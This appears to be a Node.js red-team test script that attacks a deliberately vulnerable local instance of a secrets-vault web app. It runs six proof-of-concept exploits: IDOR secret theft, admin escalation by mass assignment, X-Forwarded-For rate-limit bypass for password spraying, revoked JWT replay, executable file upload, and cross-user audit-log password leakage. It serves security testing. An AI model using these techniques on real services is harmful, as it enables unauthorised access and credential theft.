#!/usr/bin/env node
/**
 * Local Red-Team Proof-of-Concept Attack Suite (Phase 8)
 *
 * Strictly targets a local in-process HTTP server bound to 127.0.0.1
 * running on the isolated `vulnerable` branch.
 */

process.env.NODE_ENV = 'development';
process.env.STORAGE_TYPE = 'memory';
process.env.AUTH_RATE_LIMIT = '5';

const http = require('http');
const crypto = require('crypto');
const { initDatabase, closeDatabase } = require('../src/db/database');
const { resetRateLimits } = require('../src/gateway/rate-limiter');
const { resetStorageClient } = require('../src/storage/minio');
const { createApp } = require('../src/app');

function requestJson(baseUrl, method, path, { headers = {}, body = null } = {}) {
  return new Promise((resolve, reject) => {
    const url = new URL(path, baseUrl);
    const payload = body !== null ? JSON.stringify(body) : null;
    const reqHeaders = { ...headers };
    if (payload !== null) {
      reqHeaders['Content-Type'] = 'application/json';
      reqHeaders['Content-Length'] = Buffer.byteLength(payload);
    }

    const req = http.request(url, { method, headers: reqHeaders }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        let json = null;
        try {
          json = JSON.parse(raw);
        } catch {
          // non-JSON body
        }
        resolve({ status: res.statusCode, headers: res.headers, body: json, raw });
      });
    });

    req.on('error', reject);
    if (payload !== null) req.write(payload);
    req.end();
  });
}

function requestMultipart(baseUrl, path, { headers = {}, filename, content }) {
  return new Promise((resolve, reject) => {
    const url = new URL(path, baseUrl);
    const boundary = '----RedTeamBoundary' + crypto.randomBytes(6).toString('hex');
    const bodyParts = [
      `--${boundary}\r\n`,
      `Content-Disposition: form-data; name="file"; filename="${filename}"\r\n`,
      `Content-Type: application/x-sh\r\n\r\n`,
      content,
      `\r\n--${boundary}--\r\n`
    ];
    const payload = Buffer.from(bodyParts.join(''), 'utf8');

    const req = http.request(
      url,
      {
        method: 'POST',
        headers: {
          ...headers,
          'Content-Type': `multipart/form-data; boundary=${boundary}`,
          'Content-Length': payload.length
        }
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const raw = Buffer.concat(chunks).toString('utf8');
          let json = null;
          try {
            json = JSON.parse(raw);
          } catch {
            // non-JSON
          }
          resolve({ status: res.statusCode, headers: res.headers, body: json, raw });
        });
      }
    );

    req.on('error', reject);
    req.write(payload);
    req.end();
  });
}

async function run() {
  closeDatabase();
  initDatabase(':memory:');
  await resetRateLimits();
  resetStorageClient();

  const app = createApp({ enableRateLimit: true });
  const server = http.createServer(app);
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  console.log(`[RED TEAM] Attacking local vulnerable instance at ${baseUrl}\n`);

  const results = {};

  try {
    // Setup Victim account + secret
    const victimEmail = 'victim@local.test';
    const victimPwd = 'VictimPass1!';
    await requestJson(baseUrl, 'POST', '/api/auth/register', {
      body: { email: victimEmail, password: victimPwd }
    });
    const victimLogin = await requestJson(baseUrl, 'POST', '/api/auth/login', {
      body: { email: victimEmail, password: victimPwd }
    });
    const victimToken = victimLogin.body.accessToken;

    const createSecretRes = await requestJson(baseUrl, 'POST', '/api/vault/items', {
      headers: { Authorization: `Bearer ${victimToken}` },
      body: {
        title: 'Prod Stripe Key',
        category: 'api_key',
        secret: 'VaultSecret99!'
      }
    });
    const victimItemId = createSecretRes.body.item.id;

    // ------------------------------------------------------------------
    // Attack 01: Broken Object-Level Authorization (BOLA / IDOR)
    // ------------------------------------------------------------------
    const attackerEmail = 'attacker@local.test';
    const attackerPwd = 'Attacker1!';
    await requestJson(baseUrl, 'POST', '/api/auth/register', {
      body: { email: attackerEmail, password: attackerPwd }
    });
    const attackerLogin = await requestJson(baseUrl, 'POST', '/api/auth/login', {
      body: { email: attackerEmail, password: attackerPwd }
    });
    const attackerToken = attackerLogin.body.accessToken;

    const idorRes = await requestJson(baseUrl, 'GET', `/api/vault/items/${victimItemId}`, {
      headers: { Authorization: `Bearer ${attackerToken}` }
    });
    results.finding01 = {
      status: idorRes.status,
      leakedTitle: idorRes.body?.item?.title,
      leakedSecret: idorRes.body?.secret,
      exploited: idorRes.status === 200 && idorRes.body?.secret === 'VaultSecret99!'
    };
    console.log('[01 IDOR]', JSON.stringify(results.finding01));

    // ------------------------------------------------------------------
    // Attack 02: Vertical Privilege Escalation via Mass Assignment
    // ------------------------------------------------------------------
    const privReg = await requestJson(baseUrl, 'POST', '/api/auth/register', {
      headers: { 'X-Forwarded-For': '192.0.2.50' },
      body: { email: 'rogue@local.test', password: 'RoguePass1!', role: 'admin' }
    });
    const privLogin = await requestJson(baseUrl, 'POST', '/api/auth/login', {
      headers: { 'X-Forwarded-For': '192.0.2.50' },
      body: { email: 'rogue@local.test', password: 'RoguePass1!' }
    });
    const rogueToken = privLogin.body.accessToken;
    const adminUsersRes = await requestJson(baseUrl, 'GET', '/api/admin/users', {
      headers: { Authorization: `Bearer ${rogueToken}` }
    });
    const adminStatsRes = await requestJson(baseUrl, 'GET', '/api/admin/stats', {
      headers: { Authorization: `Bearer ${rogueToken}` }
    });
    results.finding02 = {
      registeredRole: privReg.body?.user?.role,
      adminUsersStatus: adminUsersRes.status,
      exposedUsersCount: adminUsersRes.body?.users?.length,
      adminStatsStatus: adminStatsRes.status,
      exploited: privReg.body?.user?.role === 'admin' && adminUsersRes.status === 200
    };
    console.log('[02 Mass Assignment]', JSON.stringify(results.finding02));

    // ------------------------------------------------------------------
    // Attack 03: Rate-Limit Bypass via X-Forwarded-For Spoofing (Password Spray)
    // ------------------------------------------------------------------
    const rateResults = [];
    for (let i = 1; i <= 10; i++) {
      const r = await requestJson(baseUrl, 'POST', '/api/auth/login', {
        headers: { 'X-Forwarded-For': `198.51.100.${i}` },
        body: { email: `spray${i}@local.test`, password: 'WrongPass1!' }
      });
      rateResults.push({
        attempt: i,
        spoofedIp: `198.51.100.${i}`,
        status: r.status,
        remaining: r.headers['x-ratelimit-remaining']
      });
    }
    const allBypassed = rateResults.every((r) => r.status !== 429 && r.remaining === '4');
    results.finding03 = {
      authLimitConfigured: 5,
      attemptsSent: rateResults.length,
      hit429: rateResults.some((r) => r.status === 429),
      sampleHeaders: rateResults.slice(0, 3),
      exploited: allBypassed
    };
    console.log('[03 Rate-Limit Bypass]', JSON.stringify(results.finding03));

    // ------------------------------------------------------------------
    // Attack 04: Revoked Session JWT Replay
    // ------------------------------------------------------------------
    const sessLogin = await requestJson(baseUrl, 'POST', '/api/auth/login', {
      headers: { 'X-Forwarded-For': '203.0.113.10' },
      body: { email: victimEmail, password: victimPwd }
    });
    const stolenJwt = sessLogin.body.accessToken;
    const sessList = await requestJson(baseUrl, 'GET', '/api/sessions', {
      headers: { Authorization: `Bearer ${stolenJwt}` }
    });
    const currentSess = (sessList.body?.sessions || []).find((s) => s.isCurrent);
    const revokeRes = await requestJson(baseUrl, 'DELETE', `/api/sessions/${currentSess.id}`, {
      headers: { Authorization: `Bearer ${stolenJwt}` }
    });
    const replayRes = await requestJson(baseUrl, 'GET', '/api/vault/items', {
      headers: { Authorization: `Bearer ${stolenJwt}` }
    });
    results.finding04 = {
      revokedSessionId: currentSess.id,
      revokeStatus: revokeRes.status,
      replayStatus: replayRes.status,
      itemsAccessibleAfterRevoke: replayRes.body?.items?.length,
      exploited: revokeRes.status === 200 && replayRes.status === 200
    };
    console.log('[04 Revoked JWT Replay]', JSON.stringify(results.finding04));

    // ------------------------------------------------------------------
    // Attack 05: Unrestricted Executable Upload & Raw Header Reflection
    // ------------------------------------------------------------------
    const dangerousName = 'evil-payload.sh';
    const uploadRes = await requestMultipart(baseUrl, '/api/files/upload', {
      headers: {
        Authorization: `Bearer ${attackerToken}`,
        'X-Forwarded-For': '203.0.113.20'
      },
      filename: dangerousName,
      content: '#!/bin/sh\necho pwned\n'
    });
    const uploadedId = uploadRes.body?.file?.id;
    const downloadRes = await requestJson(baseUrl, 'GET', `/api/files/${uploadedId}/download`, {
      headers: {
        Authorization: `Bearer ${attackerToken}`,
        'X-Forwarded-For': '203.0.113.21'
      }
    });
    results.finding05 = {
      uploadStatus: uploadRes.status,
      storedFilename: uploadRes.body?.file?.filename,
      downloadStatus: downloadRes.status,
      contentDisposition: downloadRes.headers['content-disposition'],
      exploited:
        uploadRes.status === 201 &&
        uploadRes.body?.file?.filename === dangerousName &&
        downloadRes.status === 200 &&
        String(downloadRes.headers['content-disposition']).includes(dangerousName)
    };
    console.log('[05 Unrestricted Executable Upload]', JSON.stringify(results.finding05));

    // ------------------------------------------------------------------
    // Attack 06: Audit Log Secret Leakage & Cross-User Audit Exposure
    // ------------------------------------------------------------------
    await requestJson(baseUrl, 'POST', '/api/auth/login', {
      headers: { 'X-Forwarded-For': '203.0.113.30' },
      body: { email: victimEmail, password: 'VictimTypedSecret1!' }
    });
    const auditRes = await requestJson(baseUrl, 'GET', '/api/audit?action=AUTH_LOGIN_FAILED', {
      headers: {
        Authorization: `Bearer ${attackerToken}`,
        'X-Forwarded-For': '203.0.113.31'
      }
    });
    const leakedEntry = (auditRes.body?.logs || []).find(
      (l) => l.actor_email === victimEmail && l.details && l.details.attemptedPassword
    );
    results.finding06 = {
      auditQueryStatus: auditRes.status,
      totalLogsVisibleToStandardUser: auditRes.body?.logs?.length,
      victimEmailExposed: Boolean(leakedEntry),
      leakedPasswordValue: leakedEntry?.details?.attemptedPassword || null,
      exploited: auditRes.status === 200 && leakedEntry?.details?.attemptedPassword === 'VictimTypedSecret1!'
    };
    console.log('[06 Audit Secret Leak & Exposure]', JSON.stringify(results.finding06));

    const allPassed = Object.values(results).every((r) => r.exploited === true);
    console.log(`\n[SUMMARY] All 6 local Red-Team PoCs verified exploited: ${allPassed}`);
    if (!allPassed) process.exitCode = 1;
  } finally {
    server.close();
    closeDatabase();
  }
}

run().catch((err) => {
  console.error('[RED TEAM ERROR]', err);
  process.exit(1);
});
